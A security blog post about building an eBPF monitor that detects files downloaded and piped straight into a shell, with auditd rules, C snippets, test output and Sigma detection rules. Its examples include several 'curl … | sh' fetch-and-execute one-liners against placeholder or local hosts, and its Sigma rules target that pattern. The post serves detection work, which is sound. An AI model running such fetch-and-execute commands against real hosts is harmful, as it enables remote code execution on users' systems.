---
layout: post
title: Monitoring Unnamed Pipes with eBPF
permalink: /posts/ebpf-pipemon
tags: [ebpf linux]
---
{% include custom/mermaid.html %}

[https://github.com/ch0mler/ebpf-pipemon](https://github.com/ch0mler/ebpf-pipemon)

There's a particular detection I always wanted to write at Red Canary while working on the
Cloud Workload Protection project: downloading a file and piping directly into a shell.

This is a [well-known bad practice](https://kodekloud.com/blog/is-it-safe-to-pipe-curl-into-bash/), but it's
[incredibly common](https://kubikpixel.github.io/pipeinstall/), especially in Linux malware.

```sh
$ curl example.local | sh
# alternate between curl and wget using shell redirects
$ (curl example.local || wget example.local) | sh
# including base64 decoding
$ curl example.local | base64 -d | sh
```

While this is an easy command to run and interpret as a user, connecting the two sides of the pipe
is actually surprisingly complex. I've already covered how those redirections work in [The Linux Terminal](/linux-overview/terminal),
and we know the [filesystem doesn't have a persistent pipe concept](/linux-overview/linux-filesystem),
so we have to monitor some syscalls and collect some process metadata to stitch everything together.

## Pipes In The Wild

There are a lot of cases where this type of detection is highly relevant, but we don't really realize it.

Many scripting interpreters use unnamed pipes to communicate with their subprocesses:

* Python uses [pipes](https://docs.python.org/3/library/subprocess.html#subprocess.PIPE) in both `Popen` and `subprocess.run`
* Ruby uses [pipes](https://www.rubydoc.info/stdlib/core/IO.pipe) to communicate in `IO.popen` calls
* PHP's [proc_open](https://www.php.net/manual/en/function.proc-open.php) and [popen](https://www.php.net/manual/en/function.popen.php) calls both leverage unnamed pipes

Anytime malware uses shell redirects or direct piping to a shell, we know an unnamed pipe is being used and have an avenue for detection:

* [Mini Shai-Hulud](https://www.trendmicro.com/en_us/research/26/e/analyzing-teampcp-supply-chain-attacks.html) calls Python's `subprocess.run` function
* Palo Alto's Unit42 [has also documented](https://unit42.paloaltonetworks.com/cve-2024-3400/) an exploit campaign where `wget` output is piped to `bash`
* Red Canary [wrote about this technique years ago](https://www.zscaler.com/blogs/cybersecurity-best-practices/rocke-cryptominer) when analyzing
    the Rocke cryptojacking malware, and trawling through several malicious shell scripts found on Pastebin:
    [first]((https://www.zscaler.com/blogs/cybersecurity-best-practices/a-pastebin-scraper-steganography-and-a-persistent-linux-backdoor)),
    [second](https://www.zscaler.com/blogs/cybersecurity-best-practices/frankenstein-was-a-hack-the-copy-paste-cryptominer)
* At a lower level, [Trend Micro has documented](https://www.trendmicro.com/en_us/research/22/c/cyclops-blink-sets-sights-on-asus-routers--.html)
    some malware called Cyclops Blink explicitly calling the `pipe()` glibc function when targeting Asus routers

## Pipe Monitor Requirements

In order to detect this technique, we first need to identify how we want to write our detection,
and then we can back our way into an implementation. Something like:

```py
(src.startswith("curl") || src.startswith("wget")) &&
dst.endswith("sh")
```

This means we need to identify the name of both the `src` process (the pipe writer) and the `dst` process (the pipe reader).

### Pipe Reader/Writer

For every process, the PID should be tracked so we can gather additional metadata in userspace,
and the name can be extracted from the process's [command](https://www.man7.org/linux/man-pages/man5/proc_pid_comm.5.html)
or [pathname](https://www.man7.org/linux/man-pages/man5/proc_pid_exe.5.html).
The direction, on the other hand, needs to be interpreted from the standard file descriptors (STDIN or STDOUT).

We also can't just look at every process's file descriptors and look for a pipe reference,
as that would be too much load on the system; we need to first look for a pipe being created and then monitor who uses it later.
Pipes get created with either the `pipe()` or `pipe2()` syscalls - they are very similar except the latter allows
for some additional control via parameter flags. We don't really care about the type of pipe right now, so we can treat them equally.

### Pipe Creator

The `pipe()` family of syscalls ([man page here](https://www.man7.org/linux/man-pages/man2/pipe.2.html)) returns both ends of the pipe
as two file descriptors. We know the reader process and the writer process each only have access to one end of the pipe, so
neither of those processes can be the pipe originator. That really only leaves one process as our pipe creator: the parent process.

The parent process (in our case likely a shell) creates the pipe with one of these syscalls, then passes either the read end
or write end to the correct child process as a file descriptor, which sets up the correct end using the `dup()` or `dup2()` syscall.
By monitoring this pipe creation process, we can keep state until we see the parent
[fork](https://www.man7.org/linux/man-pages/man2/fork.2.html) or [clone](https://www.man7.org/linux/man-pages/man2/clone.2.html)
a new process and pass the file descriptor to it.

### Pipe Direction

Since the parent process is going to be the originator of our pipe, we also need some way of differentiating the two ends.
The reader end will have its STDIN (`/proc/$PID/fd/0`) replaced with our pipe file descriptor; the writer end will have its
STDOUT (`/proc/$PID/fd/1`) replaced with the other pipe file descriptor.

We could also look at who is connected to STDERR (`/proc/$PID/fd/2`) or any other file descriptor, but best to start simple
and focus on just one reader and one writer. If we were building this into a broader EDR sensor, it may make sense to be more comprehensive.

### Process Metadata

Endpoint detection needs to provide a lot more than just a pipe creation and some process names,
so we should try to collect more process metadata. If we are analyzing our own alert, we'll
probably ask some variation of the following questions:

* Did any process run from an unusual directory? We need **process paths**
* What URL did curl/wget interact with? We need the **reader's command line** to identify the full URL
* What did our host actually connect to? We need the **network connection(s)**  that the read/writer initiated
* What did the shell process do with the data? We need the **writer's command line** to interpret its behavior
* Why did the parent process spawn the children? We need the **parent's command line** to possibly identify a cause
* What system access did this activity have? We need the **user and group IDs** of every process involved
* (Bonus) What other processes might be related to this activity? We could gather the **cgroup** of every process involved

All this is enrichment to our initial data; it's important to operationalize this type of detection,
but technically none of it is *necessary*. If the procfs is unavailable, or if the process ends before
we can collect all this data, then that is ok; we'll just treat this as best-effort.

Additionally, while this is more state tracking than metadata, we also need to track when processes exit or
pipes are closed. This helps us avoid mixups if process PIDs or pipe IDs are reused.

### Triggering an Example

We can easily trigger this locally with Python's built-in `http.server` command and `curl`.
Create a shell script named `test.sh` or whatever with a single `whoami` command in it.

Run the Python server with `python -m http.server` to start serving files up
on `http://localhost:8000`, and download/pipe/execute our new script:

```sh
$ curl http://127.0.0.1:8000/test.sh | bash -
```

This should result in process activity like the following:

```txt
bash shell
├── creates pipe: read end fd 3, write end fd 4
├── curl
│   ├── stdout → pipe write end (fd 4) via dup2
│   └── connects to 127.0.0.1:8000 for /test.sh
└── bash
    ├── stdin ← pipe read end (fd 3) via dup2
    └── runs whoami
```

#### Audit Log Validation

A few simple auditd syscall rules shows us all the data we need, but it can be difficult to review
and relate all of them. Here's my local custom ruleset for this test:

```txt
-a always,exit -F arch=b64 -S execve -S execveat -k process_creation
-a always,exit -F arch=b64 -S connect -k netconn
-a always,exit -F arch=b64 -S dup -S dup2 -k fd_dup
-a always,exit -F arch=b64 -S pipe -S pipe2 -k pipe_creation
```

Running this, and then reviewing the output, shows the following program flow:

```mermaid
flowchart LR
    shell["bash shell<br/>PID 156796<br/>TTY pts5"]
    pipe(("<br/>pipe2() returns fds [3, 4]<br/>"))
    curl["curl<br/>PID 156930<br/>execve() · "]
    bash["bash -<br/>PID 156931<br/>execve() · "]
    server["127.0.0.1:8000"]
    whoami["whoami<br/>PID 156933<br/>execve() · "]

    shell -->|"spawns"| curl
    shell -->|"spawns"| bash
    shell -->|"pipe2() returns fds [3, 4]"| pipe
    curl -->|"dup2(4, 1) <br/>stdout to pipe"| pipe
    pipe -->|"dup2(3, 0) br/>pipe to stdin"| bash
    curl -->|"connect()"| server
    bash -->|"parent PID 156931<br/>execve()"| whoami
```

### Final Requirements

Now we know we need:

* The process creating the pipe via `pipe()` and `pipe2()` syscalls
* The child processes receiving the pipe descriptors via `dup()` or `dup2()` syscalls
* The child process's standard input and standard output
* Process names from `comm` or `exe` values

It would also be really nice to have:

* Process PIDs so we can extract additional metadata in user space
* User and Group IDs from `status` or `loginuid` procfs entries
* Network connections via `connect()` syscall
* Process `cgroup` entries to provide additional context and possibly related processes

## Developing the Pipe Monitor

We could just keep the audit rules we have and detect on them, but that's going to be quite noisy.
Nearly every process stemming from a shell, including scheduled tasks and non-interactive processes,
will invoke `pipe` and `dup` syscalls. Additionally, based on personal experience, simply monitoring all
`connect` and `execve` calls on a server can exhaust disk usage very quickly - especially a public facing one.

Instead of using the auditd service, a lot of sensors have been rebuilt in the last ~5 years using eBPF.
This lets them have greater visibility into the system using a safe language that provides the same level of
access as kernel modules without the danger of running privileged code unabated. With eBPF, we can install
hooks on our syscalls and track how pipes are used in shell commands.

Now, we can't have eveerything sitting in kernel code - some of the data absolutely needs elevated visibility
into kernel events, but a lot of it does not. Earlier I mentioned some "nice to haves" like command lines,
user IDs, and cgroup entries; this is the perfect data to move into a userspace helper.
We can technically collect all of this with inside an eBPF helper, but since it's not critical data for this
project to run, collecting it in user space helps us avoid some added complexity.

### Building with eBPF

Admittedly, I am not a low-level developer. When starting this project, I could only describe eBPF at a high level,
and this is my first time getting even a little hands on with it. Thankfully, we do have some pretty capable LLMs
that can build software like they're trained for it. To start building correctly, we need to guide our coding agent on what we want.

With all the work we previously did, we have a solid idea of what data we need to collect and where we need to collect.
However, just saying "build me an eBPF program" isn't terribly useful. Which version of eBPF? What kernels are we targeting?
What features exist? For our case, we are just building a PoC, so we can assume a lot of modern features and a newer kernel are used.

### Preparing the Agent

To do all this, I started with an agent skill just focused on the process of building eBPF and answering these basic questions:

[linux-ebpf-development/SKILL.md](https://github.com/ch0mler/ebpf-pipemon/blob/main/.github/skills/linux-ebpf-development/SKILL.md)

We also know we'll want to use a test VM as our build environment; we need to provide a QEMU image
(this [Ubuntu Cloud image](https://cloud-images.ubuntu.com/resolute/current/) will do) and a build script so
the LLM doesn't have to rediscover how to build a test VM every time we make a program change.

[linux-ebpf-vm-validation/SKILL.md](https://github.com/ch0mler/ebpf-pipemon/blob/main/.github/skills/linux-ebpf-vm-validation/SKILL.md)

Building an agent skill is useful here, but the environment building and testing should be very deterministic to ensure
test runs are comparable - we need a script. Just like the skill creation process, we can prompt our agent to build these as well.

[linux-ebpf-vm-validation/scripts/validate_ebpf_qemu.sh](https://github.com/ch0mler/ebpf-pipemon/blob/main/.github/skills/linux-ebpf-vm-validation/scripts/validate_ebpf_qemu.sh)

[linux-ebpf-vm-validation/scripts/create_ebpf_test_image.sh](https://github.com/ch0mler/ebpf-pipemon/blob/main/.github/skills/linux-ebpf-vm-validation/scripts/create_ebpf_test_image.sh)

Finally, I like to create a project plan before building anything of medium complexity, and a new eBPF project is complex to me.
For the most part, my project plans are essentially requirements documents with some design choices and reasoning added in.
I like to work from our end goal (in this case detecting `curl|bash`) backwards to the specific data and suggested places to collect it from.
I've found using suggestions and asking an agent questions during planning are important here. There are a lot of areas I don't have
first-hand knowledge in, and the questions help me understand the agent's reasoning for why some design assumptions are good and why some
need to be thrown in the bin.

Additionally, with agent-based building, the project plan changes if the code changes significantly too. This provides me a good summary of
the agent's thought process if it makes large or complex changes that aren't immediately apparent, thereby helping me review its code better.

[PROJECT_SUMMARY.md](https://github.com/ch0mler/ebpf-pipemon/blob/main/PROJECT_SUMMARY.md)

In this project, you can see this happening in commit [a8dfdc7](https://github.com/ch0mler/ebpf-pipemon/commit/a8dfdc7ae6d30b5b22328af31b3b8d80e8d4e594).
At first, the agent included a few other legitimate methods of generating pipes and sharing them between processes, which I didn't understand.
After some further testing and scrutiny, I used the project plan document to question why those were included and ultimately decided they
aren't relevant to my overall goal of detecting scripts piped directly into shell processes, or interpreters performing suspicious operations.

### How the Monitor Works

At a really high level, we want to:

1. Fire an event when a chosen syscall is executed
2. Store related data in a shared state
3. Retrieve the stored data via a user-space helper
4. Organize data across syscalls into process-like activities
    (e.g. combine `fork`, `execve`, `pipe`, and `dup` syscalls under a single process summary)
5. Write process summaries to a log file for later reference

When firing an event, the `SEC` macro can be used with a syscall name to identify the proper hook to place:

```c
// an example macro placing a hook on the fork() syscall
SEC("tracepoint/syscalls/sys_enter_fork")
```

For saving state, we can collect process data in a struct (`bpf_get_current_pid_tgid()`) and use
a bpf map to save it (`bpf_map_update_elem()`). Some additional metadata can also be collected at this point if it
makes sense, such as the process command (`bpf_get_current_comm()`), which is our fallback if the full path is unavailable.

```c
int remember_call(unsigned long arg1, unsigned long arg2, __u32 flags, __u32 call) {
    __u64 pid_tgid = bpf_get_current_pid_tgid();
    struct pending_call pending = {
        .arg1 = arg1,
        .arg2 = arg2,
        .flags = flags,
        .call = call,
    };

    if (bpf_map_update_elem(&pending_calls, &pid_tgid, &pending, BPF_ANY))
        increment_stat(PIPE_STAT_PENDING_UPDATE_FAILURES);

    return 0;
}
```

On the user-space side, we need to attach to our load eBPF program, watch the program's emitted events, and react accordingly.
Something like the following:

```c
skel = pipe_monitor_bpf__open();
pipe_monitor_bpf__load(skel);
pipe_monitor_bpf__attach(skel);
ring = ring_buffer__new(bpf_map__fd(skel->maps.events), handle_event, NULL, NULL);
```

Once we start receiving events, this side simply copies elements from the ring buffer in kernel-space back into user-space,
organizes them based on our needs (pipe summaries, connections, directions, etc.), and then performs our various
metadata lookups. *Note*: The below code snips out a lot of logic for general readability.

```c
// full process path
readlink(proc_path, metadata->exe, sizeof(metadata->exe) - 1);
...
// process command line
snprintf(proc_path, sizeof(proc_path), "/proc/%u/cmdline", pid);
/* proc cmdline is NUL-separated argv; render it as a readable line. */
for (ssize_t i = 0; i < cmdline_len; i++) {
    if (metadata->cmdline[i] == '\0')
        metadata->cmdline[i] = ' ';
}
metadata->cmdline[cmdline_len] = '\0';
...
// full name, UID, and parent PID
snprintf(proc_path, sizeof(proc_path), "/proc/%u/status", pid);
strncmp(line, "Name:", 5)
metadata->comm[name_len] = '\0';
sscanf(line, "Uid:%u", &value)
metadata->uid = (int)value;
sscanf(line, "PPid:%u", &value)
metadata->ppid = (int)value;
...
// cgroup path
snprintf(proc_path, sizeof(proc_path), "/proc/%u/cgroup", pid)
strncmp(line, "0::", 3)
/* the "line + 3" means chop off the '0::' prefix that we used to find the correct path */
memcpy(metadata->cgroup_path, line + 3, cgroup_path_len);
```

### Final Monitor

Now, this eBPF monitor is not ready for production deployment. If we were building a more comprehensive solution,
we'd want to carefully scrutinize its resource consumption, ensure we have memory and error tracking really tightened up,
and dig into some of those pipe creation methods that I intentionally removed to be extra comprehensive. In my experience,
companies that deploy Linux endpoint monitors are highly sensitive to production outages, so they really scrutinize
the resource impact a lot more than even the feature set.

Even still, our goal is not to sell this to a company as an EDR solution, so I'm pretty pleased with how it works for now.
Let's take a peek at the final output and ensure we can use it to build the detection we want:

```sh
event=pipe_summary pipe_id=1
    creator_pid=1569 creator_syscall=pipe2 creator_flags=0x00000000 creator_comm="bash" creator_exe="/usr/bin/bash"
    creator_cmdline="bash /tmp/pipe-monitor-smoke-20261216/test_pipe_monitor.sh --helper /tmp/pipe-monitor-smoke-20261216/pipe-monitor --results /tmp/pipe-monitor-smoke-results-20261216"
    creator_cgroup_path="/user.slice/user-1000.slice/session-6.scope"
    parent_pid=1566 parent_comm="sudo" parent_exe="/usr/lib/cargo/bin/sudo" connections=4
    parent_cmdline="sudo -n bash /tmp/pipe-monitor-smoke-20261216/test_pipe_monitor.sh --helper /tmp/pipe-monitor-smoke-20261216/pipe-monitor --results /tmp/pipe-monitor-smoke-results-20261216"
event=pipe_connection pipe_id=1 side=reader pid=1594 comm="whoami"
    exe="/usr/lib/cargo/bin/coreutils/whoami" cmdline="whoami" cgroup_path="/user.slice/user-1000.slice/session-6.scope"
event=pipe_connection pipe_id=1 side=reader pid=1593 comm="id"
    exe="/usr/lib/cargo/bin/coreutils/id" cmdline="id" cgroup_path="/user.slice/user-1000.slice/session-6.scope"
event=pipe_connection pipe_id=1 side=reader pid=1591 comm="bash"
    exe="/usr/bin/bash" cmdline="bash" cgroup_path="/user.slice/user-1000.slice/session-6.scope"
event=pipe_connection pipe_id=1 side=writer pid=1590 comm="curl"
    exe="/usr/bin/curl" cmdline="curl --fail --silent --show-error http://127.0.0.1:33975/test-payload.sh"
    cgroup_path="/user.slice/user-1000.slice/session-6.scope"
event=pipe_summary pipe_id=2 creator_pid=1597 creator_syscall=pipe2 creator_flags=0x00080000 creator_comm="python3" creator_exe="/usr/bin/python3.14"
    creator_cmdline="python3 -c \x0aimport socket\x0aimport subprocess\x0aimport sys\x0aimport time\x0a\x0aport = int(sys.argv[1])\x0adeadline = time.monotonic() + 5\x0awhile True:\x0a    try:\x0a        conn = socket.create_connection((\x22127.0.0.1\x22, port), timeout=1)\x0a        break\x0a    except OSError:\x0a        if time.monotonic() >= deadline:\x0a            raise\x0a        time.sleep(0.1)\x0awith conn:\x0a    for command in ([\x22id\x22], [\x22whoami\x22]):\x0a        subprocess.run(\x0a            command,\x0a            stdin=subprocess.DEVNULL,\x0a            stdout=conn,\x0a            stderr=subprocess.STDOUT,\x0a            check=True,\x0a        )\x0a    conn.shutdown(socket.SHUT_WR)\x0a 50575"
    creator_cgroup_path="/user.slice/user-1000.slice/session-6.scope"
    parent_pid=1569 parent_comm="bash" parent_exe="/usr/bin/bash" connections=0
    parent_cmdline="bash /tmp/pipe-monitor-smoke-20261216/test_pipe_monitor.sh --helper /tmp/pipe-monitor-smoke-20261216/pipe-monitor --results /tmp/pipe-monitor-smoke-results-20261216"
event=pipe_summary pipe_id=3 creator_pid=1597 creator_syscall=pipe2 creator_flags=0x00080000 creator_comm="python3" creator_exe="/usr/bin/python3.14"
    creator_cmdline="python3 -c \x0aimport socket\x0aimport subprocess\x0aimport sys\x0aimport time\x0a\x0aport = int(sys.argv[1])\x0adeadline = time.monotonic() + 5\x0awhile True:\x0a    try:\x0a        conn = socket.create_connection((\x22127.0.0.1\x22, port), timeout=1)\x0a        break\x0a    except OSError:\x0a        if time.monotonic() >= deadline:\x0a            raise\x0a        time.sleep(0.1)\x0awith conn:\x0a    for command in ([\x22id\x22], [\x22whoami\x22]):\x0a        subprocess.run(\x0a            command,\x0a            stdin=subprocess.DEVNULL,\x0a            stdout=conn,\x0a            stderr=subprocess.STDOUT,\x0a            check=True,\x0a        )\x0a    conn.shutdown(socket.SHUT_WR)\x0a 50575"
    creator_cgroup_path="/user.slice/user-1000.slice/session-6.scope"
    parent_pid=1569 parent_comm="bash" parent_exe="/usr/bin/bash"  connections=0
    parent_cmdline="bash /tmp/pipe-monitor-smoke-20261216/test_pipe_monitor.sh --helper /tmp/pipe-monitor-smoke-20261216/pipe-monitor --results /tmp/pipe-monitor-smoke-results-20261216"
```

### Sigma Correlation

Most SIEMs would be able to do this easily, but for our purposes the output should be
easy enough to read to make a correlation Sigma rule.

These two event rules select the reader and writer `pipe_connection` records; the correlation
then requires both rules to match with the same `pipe_id` within one minute.

```yaml
---
title: Pipe Connection Reader Is Downloader
id: 894f80d2-8e32-4e8e-a2c7-bff97c5ad116
status: test
logsource:
  product: linux
  service: ebpf_pipemon
detection:
  selection:
    event: pipe_connection
    side: reader
    comm|contains:
      - curl
      - wget
  condition: selection
---
title: Pipe Connection Writer Is Shell
id: 5300ae18-2c2d-43e4-8e60-9cc10fb32eab
status: test
logsource:
  product: linux
  service: ebpf_pipemon
detection:
  selection:
    event: pipe_connection
    side: writer
    comm|endswith: sh
  condition: selection
---
title: Download and Pipe to Shell
id: 49a93e5c-8452-42f3-a736-29628c07d1ee
status: test
correlation:
  type: temporal
  rules:
    - 894f80d2-8e32-4e8e-a2c7-bff97c5ad116
    - 5300ae18-2c2d-43e4-8e60-9cc10fb32eab
  group-by:
    - pipe_id
  timespan: 1m
  condition:
    gte: 2
level: medium
```

Save these as separate rule files and adjust the `logsource` to match your Sigma pipeline's
mapping for the monitor output. The correlation is unordered: it matches if both sides are
observed for the same `pipe_id` within the time window, regardless of which event arrives first.

## MITRE ATT&CK References

* [ATT&CK Technique T1559: Inter-Process Communication](https://attack.mitre.org/techniques/T1559/)
* [Detect Abuse of Inter-Process Communication (T1559)](https://attack.mitre.org/detectionstrategies/DET0493/)
* [ATT&CK Data Components: Named Pipe Metadata](https://attack.mitre.org/datacomponents/DC0048/)
    * Notice there is no "unnamed pipe" data component - a blind spot!

## Additional Sources

* [Falco: Tracing System Calls Using eBPF - Part 1](https://falco.org/blog/tracing-syscalls-using-ebpf-part-1/)
